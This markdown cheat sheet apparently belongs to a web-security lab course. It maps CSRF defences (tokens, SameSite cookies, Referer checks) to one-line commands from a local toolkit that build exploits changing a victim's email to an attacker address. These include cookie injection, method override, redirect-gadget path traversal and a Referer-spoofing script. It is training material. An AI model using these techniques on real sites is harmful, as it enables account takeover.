# CSRF

Resend the sensitive request in Burp Repeater, see which defence guards it, and follow that section. 
```
request carries a csrf token  → (1) token
only works same-site          → (2) samesite
checked against Referer       → (3) referer
```

## (1) token

Probe the token in Repeater, then pick the line that matches:

```
# dropping the csrf param is still accepted
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net
# POST→GET drops the token check
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --method GET
# swapping in your own valid csrf token still succeeds
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --token-name csrf --token-value <valid-token>
# tampering the csrfKey cookie fails the request but keeps you logged in
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --token-name csrf --token-value <valid-token> --inject-name csrfKey --inject-value <valid-csrfKey> --inject-path /?search=test
# any csrf param is accepted as long as it equals the csrf cookie
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --token-name csrf --token-value fake --inject-name csrf --inject-value fake --inject-path /?search=test
```

## (2) samesite

Read the session cookie's `SameSite` attribute in Repeater, then pick the line that matches:

```
# Lax: a GET is accepted via _method=POST
python -m lib.csrf.method_override <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net
# Strict: reach the request through an on-site redirect gadget, path-traversing back to root
python -m lib.csrf.client_redirect <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --field submit=1 --redirect /post/comment/confirmation --redirect-param postId --traversal 1/../..
```

## (3) referer

Strip / tamper the `Referer` in Repeater, then pick the line that matches:

```
# accepted when Referer is absent
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --referrer no-referrer
# accepted if Referer merely contains the domain
python -m lib.csrf.form <lab-url> <exploit-url> --action /my-account/change-email --field email=attacker@evil-user.net --referrer unsafe-url --prefix '<script>history.pushState("", "", "/?<lab-host>")</script>'
```
